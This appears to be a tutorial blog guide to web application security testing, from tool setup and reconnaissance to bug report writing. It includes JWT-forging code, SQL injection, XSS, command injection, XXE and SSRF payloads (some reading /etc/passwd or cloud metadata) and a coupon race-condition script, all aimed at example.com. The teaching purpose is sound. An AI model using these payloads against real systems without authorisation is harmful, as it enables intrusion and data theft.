# The Ultimate Web Security Testing Guide (2024)
## From Zero to Hero: Complete Methodology

### Introduction

This comprehensive guide covers everything you need to know about web application security testing. Whether you're a beginner looking to start bug bounty hunting or an experienced security professional, this guide provides a complete methodology for finding vulnerabilities.

### Table of Contents

1. [Setting Up Your Testing Environment](#setup)
2. [Understanding Web Technologies](#technologies)
3. [Reconnaissance & Information Gathering](#recon)
4. [Authentication & Authorization Testing](#auth)
5. [Input Validation & Injection Attacks](#injection)
6. [Session Management](#session)
7. [Business Logic Vulnerabilities](#business)
8. [API Security Testing](#api)
9. [Modern Web Application Attacks](#modern)
10. [Reporting & Communication](#reporting)

### Chapter 1: Setting Up Your Testing Environment

#### Essential Tools

**Proxy Tools:**
- Burp Suite Community/Professional
- OWASP ZAP (Free alternative)
- mitmproxy (Command-line)

**Browser Extensions:**
- FoxyProxy (Proxy management)
- Wappalyzer (Technology detection)
- Cookie Editor (Cookie manipulation)
- JSON Viewer (API testing)

**Command Line Tools:**
```bash
# Installation on Kali/Parrot
sudo apt update
sudo apt install -y nmap sqlmap nikto dirb gobuster

# Additional tools
pip3 install pwntools
go install github.com/projectdiscovery/nuclei/v2/cmd/nuclei@latest
```

#### Practice Environments

**Legal Testing Grounds:**
- DVWA (Damn Vulnerable Web Application)
- WebGoat
- HackTheBox
- TryHackMe
- PortSwigger Web Security Academy

### Chapter 2: Understanding Web Technologies

#### HTTP Protocol Deep Dive

**Request Methods:**
- GET: Retrieve data
- POST: Submit data
- PUT: Update/Replace
- DELETE: Remove resource
- PATCH: Partial update
- OPTIONS: CORS preflight

**Headers Analysis:**
```http
GET /api/user HTTP/1.1
Host: example.com
User-Agent: Mozilla/5.0
Accept: application/json
Authorization: Bearer token123
X-Requested-With: XMLHttpRequest
```

**Common Vulnerability Indicators:**
- Missing security headers
- Verbose error messages
- Insecure cookie flags
- CORS misconfigurations

### Chapter 3: Reconnaissance & Information Gathering

#### Passive Reconnaissance

**Subdomain Enumeration:**
```bash
# Using subfinder
subfinder -d example.com -o subdomains.txt

# Using amass
amass enum -d example.com -o subdomains.txt
```

**Technology Stack Detection:**
- Wappalyzer browser extension
- BuiltWith.com
- WhatWeb command line tool

**Directory & File Discovery:**
```bash
# Using gobuster
gobuster dir -u https://example.com -w /usr/share/wordlists/dirb/common.txt

# Using ffuf
ffuf -u https://example.com/FUZZ -w wordlist.txt
```

#### Active Reconnaissance

**Port Scanning:**
```bash
# Nmap comprehensive scan
nmap -sC -sV -p- example.com

# Service enumeration
nmap -sV --script=vuln example.com
```

**Vulnerability Scanning:**
```bash
# Nuclei templates
nuclei -u https://example.com -t ~/nuclei-templates/

# Nikto web scanner
nikto -h https://example.com
```

### Chapter 4: Authentication & Authorization Testing

#### Authentication Bypass Techniques

**Common Vulnerabilities:**
1. Weak password policies
2. Missing rate limiting
3. Predictable session tokens
4. Insecure password reset
5. JWT vulnerabilities

**Testing Checklist:**
- [ ] Try default credentials (admin:admin)
- [ ] Test password complexity requirements
- [ ] Check for account lockout mechanisms
- [ ] Test session token randomness
- [ ] Verify password reset flow security

**JWT Attacks:**
```python
# None algorithm attack
import jwt
token = jwt.encode({"user": "admin"}, key="", algorithm="none")

# RS256 to HS256 confusion
# If server expects RS256 but accepts HS256
token = jwt.encode({"user": "admin"}, key=public_key, algorithm="HS256")
```

#### Authorization Testing

**IDOR (Insecure Direct Object Reference):**
```http
# Test accessing other users' data
GET /api/users/123/profile
GET /api/users/124/profile  # Try incrementing IDs

# Test with different user sessions
# User A session -> Access User B resources
```

**Privilege Escalation:**
- Vertical: User → Admin
- Horizontal: User A → User B

### Chapter 5: Input Validation & Injection Attacks

#### SQL Injection

**Detection Techniques:**
```sql
' OR '1'='1
' OR '1'='1' --
' OR '1'='1' /*
admin' --
' UNION SELECT NULL--
```

**Automated Testing:**
```bash
# SQLMap
sqlmap -u "https://example.com/page?id=1" --dbs
sqlmap -u "https://example.com/page?id=1" --batch --risk=3 --level=5
```

#### Cross-Site Scripting (XSS)

**Types:**
1. Reflected XSS
2. Stored XSS
3. DOM-based XSS

**Test Payloads:**
```javascript
<script>alert('XSS')</script>
<img src=x onerror=alert('XSS')>
<svg onload=alert('XSS')>
"><script>alert('XSS')</script>
javascript:alert('XSS')
```

**Bypass Techniques:**
- Case variations: `<ScRiPt>alert(1)</ScRiPt>`
- Encoding: `&#x3C;script&#x3E;`
- Event handlers: `<img src=x onerror=alert(1)>`

#### Command Injection

**Test Payloads:**
```bash
; ls -la
| cat /etc/passwd
&& whoami
`id`
$(whoami)
```

### Chapter 6: Session Management

#### Session Token Analysis

**What to Check:**
- Token length (should be 128+ bits)
- Entropy/randomness
- Expiration time
- Secure flags (HttpOnly, Secure, SameSite)

**Testing:**
```python
# Analyze session tokens
import base64
token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9..."
decoded = base64.b64decode(token)
print(decoded)
```

#### Session Fixation

**Attack Scenario:**
1. Attacker obtains session ID
2. Forces victim to use same session ID
3. Victim authenticates
4. Attacker uses session ID to access victim's account

**Prevention:**
- Regenerate session ID after authentication
- Use secure, random session tokens

### Chapter 7: Business Logic Vulnerabilities

#### Common Issues

**Race Conditions:**
```python
# Example: Coupon code applied multiple times
import threading

def apply_coupon():
    requests.post("https://example.com/apply-coupon", 
                  json={"code": "SAVE50"})

threads = [threading.Thread(target=apply_coupon) for _ in range(10)]
for t in threads:
    t.start()
```

**Price Manipulation:**
- Intercept requests and modify prices
- Test negative quantities
- Check for client-side validation only

**Workflow Bypasses:**
- Skip payment steps
- Access admin features directly
- Bypass multi-step processes

### Chapter 8: API Security Testing

#### REST API Testing

**Common Vulnerabilities:**
1. Missing authentication
2. Excessive data exposure
3. Mass assignment
4. Broken object level authorization
5. Injection attacks

**Testing Methodology:**
```bash
# Test unauthenticated access
curl https://api.example.com/users

# Test IDOR
curl -H "Authorization: Bearer token" https://api.example.com/users/1
curl -H "Authorization: Bearer token" https://api.example.com/users/2

# Test mass assignment
curl -X POST https://api.example.com/users \
  -H "Content-Type: application/json" \
  -d '{"username":"test","role":"admin"}'
```

#### GraphQL Security

**Introspection Queries:**
```graphql
query {
  __schema {
    types {
      name
      fields {
        name
        type {
          name
        }
      }
    }
  }
}
```

**Common Attacks:**
- Query depth attacks
- Batch queries (rate limit bypass)
- Injection in arguments

### Chapter 9: Modern Web Application Attacks

#### Server-Side Request Forgery (SSRF)

**Test Payloads:**
```
http://localhost:80
http://127.0.0.1:22
http://169.254.169.254/latest/meta-data/  # AWS metadata
http://[::]:80/
```

**Bypass Techniques:**
- URL encoding
- DNS rebinding
- Redirect chains

#### XML External Entity (XXE)

**Test Payload:**
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
<productId>&xxe;</productId>
</stockCheck>
```

### Chapter 10: Reporting & Communication

#### Writing Effective Reports

**Structure:**
1. Title (clear and concise)
2. Summary (1-2 sentences)
3. Severity (Critical/High/Medium/Low)
4. Description (detailed explanation)
5. Steps to Reproduce (numbered list)
6. Impact (what attacker can do)
7. Remediation (how to fix)
8. References (links to documentation)

**Example Report:**
```markdown
# SQL Injection in User Search Feature

## Summary
SQL injection vulnerability allows attackers to extract database contents.

## Severity
Critical (CVSS: 9.8)

## Description
The user search parameter is vulnerable to SQL injection, allowing 
attackers to execute arbitrary SQL queries.

## Steps to Reproduce
1. Navigate to https://example.com/search
2. Enter payload: ' UNION SELECT username,password FROM users--
3. Observe database contents in response

## Impact
- Access to all user credentials
- Potential database takeover
- Data breach of sensitive information

## Remediation
Use parameterized queries or prepared statements:
```python
cursor.execute("SELECT * FROM users WHERE id = ?", (user_id,))
```
```

### Conclusion

Web security testing requires a systematic approach, continuous learning, and ethical behavior. Always test within legal boundaries and report vulnerabilities responsibly.

**Key Takeaways:**
- Always get permission before testing
- Document everything
- Start with reconnaissance
- Test methodically
- Write clear reports
- Keep learning

**Resources:**
- OWASP Testing Guide
- PortSwigger Web Security Academy
- HackTheBox
- TryHackMe
- Bug Bounty platforms (HackerOne, Bugcrowd)

---

*This guide is part of our comprehensive security toolkit. For more resources, visit our [products page](https://pantaclementino.github.io/web-security-blog/products.html).*
